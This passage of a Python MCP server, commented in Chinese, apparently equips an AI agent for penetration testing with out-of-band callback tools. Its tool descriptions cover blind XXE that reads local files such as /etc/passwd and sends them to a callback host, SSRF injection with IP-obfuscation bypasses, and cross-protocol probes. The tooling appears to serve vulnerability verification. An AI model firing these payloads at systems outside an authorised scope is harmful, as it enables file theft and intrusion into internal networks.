        lines.append("✓ 命中已落库（自测记录 %d 条，已清理）" % n)
    else:
        lines.append("✗ 自测请求没有落库，检查 token 匹配逻辑")

    lines.append("")
    if is_private_ip(host):
        if ok_any and n:
            lines.append("结论：监听与落库正常，但回连主机未配置。补上 OOB_PUBLIC_HOST 后即可对外验证。")
        else:
            lines.append("结论：监听或落库异常，先看上面的 ✗ 项。")
    elif ok_any and n:
        lines.append("结论：回连信道工作正常，可对外发起验证。")
    else:
        lines.append("结论：信道异常。若公网不可达，先确认腾讯云安全组是否放行 %s 端口。" %
                     ",".join(str(p) for p in PORTS))
    return "\n".join(lines), False


TOOL_HANDLERS = {
    "oob_new_session": tool_new_session,
    "oob_probe": tool_probe,
    "oob_payloads": tool_payloads,
    "oob_wait": tool_wait,
    "oob_hits": tool_hits,
    "oob_hit_detail": tool_hit_detail,
    "oob_status": tool_status,
    "oob_close": tool_close,
    "oob_capability": tool_capability,
    "oob_selftest": tool_selftest,
}


# ---------------------------------------------------------------------------
# 工具 schema
# ---------------------------------------------------------------------------

TOOLS = [
    {
        "name": "oob_probe",
        "description": (
            "【盲 SSRF / 盲 XXE 一步验证】建会话 → 生成对应形态的载荷 → 用**任务的出口"
            "代理**把请求打出去 → 等回连 → 回连里取外带数据 + 判定来源 IP 是否内网 → "
            "给出结论和原始请求/响应。返回里带完整请求包/响应包，可直接作为漏洞证据。"
            "\n"
            "kind=xxe：注入 XML 载荷。默认 xxe_blind_dtd（盲 XXE + 文件内容外带："
            "解析器来取我们托管的 DTD，DTD 读 file 指定的本地文件并把内容塞进回连 URL，"
            "我们就在回连的 query 里拿到文件内容）；variant 可选 xxe_inband（有回显，"
            "文件内容直接出现在响应体）/ xxe_blind_param（只回连不外带）/ xxe_oob。"
            "file 默认 file:///etc/passwd。"
            "\n"
            "kind=ssrf：把回连 URL 注入 param 指定的参数（GET 拼 query，POST 拼 body）；"
            "不填 param 则用 url= 兜底。回连成功即盲 SSRF 成立；回连来源 IP 落在内网段"
            "说明是目标内网主机代发（SSRF 内网穿透）。响应体里若出现会话标记就是"
            "**有回显型**，可直接把参数换成内网地址再打一次读内网内容。"
            "\n"
            "注意：请求从**任务绑定的 VPN 出口**发出（ARTEX 把出口代理注入本 MCP 的环境"
            "变量），不要自己再另发一遍。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "kind": {
                    "type": "string",
                    "enum": ["ssrf", "xxe"],
                    "description": "要验证的漏洞类型：ssrf=盲 SSRF，xxe=盲 XXE",
                },
                "url": {
                    "type": "string",
                    "description": "目标接口地址（要打载荷的那个 URL），必填",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP 方法，默认 xxe 用 POST、ssrf 用 GET",
                },
                "headers": {
                    "type": "object",
                    "description": "附加请求头，如 {'Content-Type':'text/xml'}；xxe 默认已带 text/xml",
                },
                "param": {
                    "type": "string",
                    "description": "ssrf：把回连 URL 注入哪个参数名（如 url、callback、image_url）；留空则用 url= 兜底",
                },
                "body_template": {
                    "type": "string",
                    "description": "xxe：自定义 XML 请求体，用 {{payload}} 占位；留空则用内置载荷",
                },
                "file": {
                    "type": "string",
                    "description": "xxe：外带读取的本地文件，默认 file:///etc/passwd",
                },
                "exfil_encoding": {
                    "type": "string",
                    "enum": ["raw", "php_base64"],
                    "description": ("xxe：外带编码。raw=原样（适合单行文件）；"
                                    "php_base64=用 PHP filter 做 base64（多行文件如 "
                                    "/etc/passwd 必须用这个，否则换行会把 HTTP 请求打崩）；"
                                    "目标不是 PHP 时用 raw"),
                },
                "variant": {
                    "type": "string",
                    "description": "xxe：xxe_blind_dtd / xxe_inband / xxe_blind_param / xxe_oob；ssrf：baseline 等变体",
                },
                "timeout": {
                    "type": "integer",
                    "description": "等待回连的秒数，默认 30，最大 300。异步/队列型目标要调大",
                },
                "label": {
                    "type": "string",
                    "description": "会话标签，建议写「目标-漏洞类型-参数」",
                },
                "note": {
                    "type": "string",
                    "description": "备注：注入点位置、预期回连方式等",
                },
            },
            "required": ["kind", "url"],
        },
    },
    {
        "name": "oob_new_session",
        "description": (
            "【带外验证第一步】新建一个带外（OOB）回连会话，返回可直接注入目标的回连 URL 列表。"
            "用于验证只有带外信号才能确认的漏洞：SSRF、XXE、盲 RCE、盲 SQLi、SSTI、"
            "反序列化/JNDI、图片或 PDF 渲染器出网等。"
            "返回的标准载荷形如 http://<本机公网IP>:<端口>/t/<token>/<变体tag>，"
            "同一会话内含多种 IP 书写绕过变体（十进制/十六进制/八进制/IPv6 映射/userinfo 混淆/泛解析域名），"
            "每个变体 tag 不同，命中后可反查是哪个变体穿透的。"
            "建完会话后必须先注入载荷，再调 oob_wait 等待，不要直接下结论。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "label": {
                    "type": "string",
                    "description": "会话标签，建议写「目标-漏洞类型-参数」，如 ys7-open-upload-ssrf，便于多会话并行时区分",
                },
                "note": {
                    "type": "string",
                    "description": "备注：目标 URL、注入点参数名、预期回连方式等",
                },
                "extra_hosts": {
                    "type": ["array", "string"],
                    "description": "额外的自定义回连主机（URL 或 host:port），如自有域名；留空用默认公网 IP",
                    "items": {"type": "string"},
                },
            },
        },
    },
    {
        "name": "oob_payloads",
        "description": (
            "【换变体重试】为已存在的会话重新生成回连载荷。"
            "当某个变体没有回连时，用它拿其他绕过写法（十进制 IP、十六进制、IPv6 映射、"
            "userinfo 混淆、泛解析域名等）再打一遍。variant_set=minimal 只返回标准载荷。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "session_id": {"type": "string", "description": "会话 ID（oob_new_session 返回）"},
                "variant_set": {
                    "type": "string",
                    "enum": ["full", "bypass", "minimal"],
                    "default": "full",
                    "description": "载荷集合：full=标准+全部绕过变体，bypass=仅绕过变体，minimal=仅标准载荷",
                },
            },
            "required": ["session_id"],
        },
    },
    {
        "name": "oob_wait",
        "description": (
            "【带外验证核心】阻塞等待指定会话收到回连，最多 timeout 秒。"
            "注入载荷后立刻调用它。收到命中时返回完整请求信息（方法/路径/来源IP/UA/请求体）"
            "并给出判定要点；等待超时则返回未命中的可能原因清单（不是工具错误）。"
            "注意：未回连 ≠ 无漏洞（目标可能不出网或载荷被拦），应换变体重试或改用内网探测手法。"
            "多个意图并行时用 after_hit_id 只取更新的命中，避免重复读到同一条。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "session_id": {"type": "string", "description": "会话 ID"},
                "timeout": {
                    "type": "integer",
                    "default": 60,
                    "minimum": 1,
                    "maximum": 300,
                    "description": "最长等待秒数，默认 60。异步触发（队列/定时任务）建议给到 120-300",
                },
                "after_hit_id": {
                    "type": "integer",
                    "default": 0,
                    "description": "只返回 id 大于该值的命中，用于连续轮询时不重复读旧命中",
                },
            },
            "required": ["session_id"],
        },
    },
    {
        "name": "oob_hits",
        "description": (
            "列出命中记录（默认最近 30 条）。不传 session_id 则查全部会话。"
            "用于复盘一次验证里所有回连，或确认是否有扫描器噪音。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "session_id": {"type": "string", "description": "会话 ID，留空查全部"},
                "limit": {
                    "type": "integer",
                    "default": 30,
                    "minimum": 1,
                    "maximum": 200,
                    "description": "返回条数上限，默认 30",
                },
            },
        },
    },
    {
        "name": "oob_hit_detail",
        "description": (
            "查看单条命中的完整请求头与请求体（最多 64KB）。"
            "写漏洞证据、判断注入是否带出数据、确认请求方法/Content-Type 时用它。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "hit_id": {"type": "integer", "description": "命中 ID（oob_hits 或 oob_wait 返回）"},
            },
            "required": ["hit_id"],
        },
    },
    {
        "name": "oob_status",
        "description": (
            "查看 OOB 信道状态：监听端口、回连主机、噪音统计、磁盘余量、最近会话及各会话命中数。"
            "排查「为什么收不到」时先看它。"
        ),
        "inputSchema": {"type": "object", "properties": {}},
    },
    {
        "name": "oob_close",
        "description": "关闭会话，之后该 token 的回连不再入库。验证结束或误建会话时调用，保持台账干净。",
        "inputSchema": {
            "type": "object",
            "properties": {
                "session_id": {"type": "string", "description": "会话 ID"},
            },
            "required": ["session_id"],
        },
    },
    {
        "name": "oob_capability",
        "description": (
            "【判定回连方到底能做什么】生成能力探测载荷并给出已观测到的能力等级。"
            "核心价值：区分「只能单向回连的盲 SSRF」与「能跟随重定向、能处理认证、能接收大响应的渲染型客户端」——"
            "后者才具备把内网响应带回给攻击者的条件。"
            "只需注入返回的 cap_a1 一条，后续 a2→a3(401)→a4(1MB) 由目标自己的重定向跟随自动完成。"
            "同时给出 file:// / gopher:// / dict:// 跨协议探测载荷，并明确说明这类跳转收不到回连属正常、"
            "不能据此证明目标读文件成功（读本地文件必须有回显通道或 Windows UNC 侧信道）。"
            "验证 SSRF/XXE 定性、判断能否升级为中高危时调用。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "session_id": {"type": "string", "description": "会话 ID"},
            },
            "required": ["session_id"],
        },
    },
    {
        "name": "oob_selftest",
        "description": (
            "信道自检：验证 SQLite 可写、端口在听、本机能从公网地址打回自己并落库。"
            "首次部署、怀疑信道不通、或安全组被改过时调用。会创建并自动清理临时会话。"
        ),
        "inputSchema": {"type": "object", "properties": {}},
    },
]


def call_tool(name, arguments):
    handler = TOOL_HANDLERS.get(name)
    if handler is None:
        return ("未知工具: %s（可用: %s）" % (name, ", ".join(TOOL_HANDLERS))), True
    args = arguments if isinstance(arguments, dict) else {}
    try:
        text, is_err = handler(args)
        return text, bool(is_err)
    except ToolError as e:
        log("工具 %s 失败: %s" % (name, e))
        return ("%s 执行失败: %s" % (name, e)), True
    except Exception as e:
        log("工具 %s 异常: %s: %s" % (name, type(e).__name__, e))
        return ("%s 执行失败: %s: %s" % (name, type(e).__name__, e)), True


# ---------------------------------------------------------------------------
# JSON-RPC 分发
# ---------------------------------------------------------------------------

def handle_initialize(params):
    requested = params.get("protocolVersion") if isinstance(params, dict) else None
    proto = requested if requested in SUPPORTED_PROTOCOLS else DEFAULT_PROTOCOL
    return {
        "protocolVersion": proto,
        "capabilities": {"tools": {"listChanged": False}},
        "serverInfo": {"name": SERVER_NAME, "version": SERVER_VERSION},
    }


def handle_tools_list(_params):
    return {"tools": TOOLS}


def handle_tools_call(params):
    if not isinstance(params, dict):
        raise ValueError("tools/call 的 params 必须是对象")
    name = params.get("name")
    if not isinstance(name, str) or not name:
        raise ValueError("tools/call 缺少工具名 name")
    text, is_err = call_tool(name, params.get("arguments"))
    return {"content": [{"type": "text", "text": text}], "isError": is_err}


def dispatch(method, params):
    if method == "initialize":
        return handle_initialize(params)
    if method == "ping":
        return {}
    if method == "tools/list":
        return handle_tools_list(params)
    if method == "tools/call":
        return handle_tools_call(params)
    if method == "resources/list":
        return {"resources": []}
    if method == "resources/templates/list":
        return {"resourceTemplates": []}
    if method == "prompts/list":
        return {"prompts": []}
    if method == "logging/setLevel":
        return {}
    raise KeyError(method)


def main():
    # 独立监听模式：只起收包线程，不读 stdin。交给 systemd 常驻。
    # 这样收包不再依赖某个 worker 的 MCP 子进程存活——MCP 随 worker 回收，监听器不该跟着死。
    if "--listen-only" in sys.argv:
        try:
            os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)
        except Exception:
            pass
        log("=== OOB 独立监听器启动 (pid=%d) ===" % os.getpid())
        start_listeners()
        try:
            while True:
                time.sleep(300)
        except KeyboardInterrupt:
            pass
        return 0

    reader = FramedReader(sys.stdin.buffer)
    writer = FramedWriter(sys.stdout.buffer)

    try:
        os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)
    except Exception:
        pass
    log("=== %s MCP 服务器启动 (pid=%d, python=%s) ===" % (
        SERVER_NAME, os.getpid(), sys.version.split()[0]))

    # 监听器先起来，工具调用时才能立刻收包
    try:
        start_listeners()
    except Exception as e:
        log("监听器启动失败（降级为只读）: %s: %s" % (type(e).__name__, e))

    while True:
        raw = reader.read_message()
        if raw is None:
            log("stdin 已关闭，退出")
            break
        writer.sync(reader.mode)
        if not raw.strip():
            continue

        try:
            msg = json.loads(raw)
        except Exception as e:
            log("报文 JSON 解析失败: %s" % e)
            writer.send({"jsonrpc": "2.0", "id": None,
                         "error": {"code": ERR_PARSE, "message": "JSON 解析失败: %s" % e}})
            continue

        if not isinstance(msg, dict):
            writer.send({"jsonrpc": "2.0", "id": None,
                         "error": {"code": ERR_INVALID_REQUEST, "message": "报文必须是 JSON 对象"}})
            continue

        method = msg.get("method")
        msg_id = msg.get("id", None)
        has_id = "id" in msg
        params = msg.get("params")

        if not has_id:
            continue

        if not isinstance(method, str) or not method:
            writer.send({"jsonrpc": "2.0", "id": msg_id,
                         "error": {"code": ERR_INVALID_REQUEST, "message": "缺少 method 字段"}})
            continue

        try:
            result = dispatch(method, params)
            writer.send({"jsonrpc": "2.0", "id": msg_id, "result": result})
            if method == "tools/call":
                tname = params.get("name") if isinstance(params, dict) else "?"
                log("tools/call %s 已返回" % tname)
        except KeyError:
            writer.send({"jsonrpc": "2.0", "id": msg_id,
                         "error": {"code": ERR_METHOD_NOT_FOUND,
                                   "message": "未实现的方法: %s" % method}})
        except ValueError as e:
            writer.send({"jsonrpc": "2.0", "id": msg_id,
                         "error": {"code": ERR_INVALID_PARAMS, "message": str(e)}})
        except Exception as e:
            log("处理方法 %s 异常: %s: %s" % (method, type(e).__name__, e))
            writer.send({"jsonrpc": "2.0", "id": msg_id,
                         "error": {"code": ERR_INTERNAL,
                                   "message": "%s: %s" % (type(e).__name__, e)}})

    log("=== %s MCP 服务器退出 ===" % SERVER_NAME)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(0)
    except SystemExit:
        raise
    except Exception as e:
        try:
            sys.stderr.write("oob_mcp 致命错误: %s: %s\n" % (type(e).__name__, e))
        except Exception:
            pass
        log("致命错误: %s: %s" % (type(e).__name__, e))
        sys.exit(1)
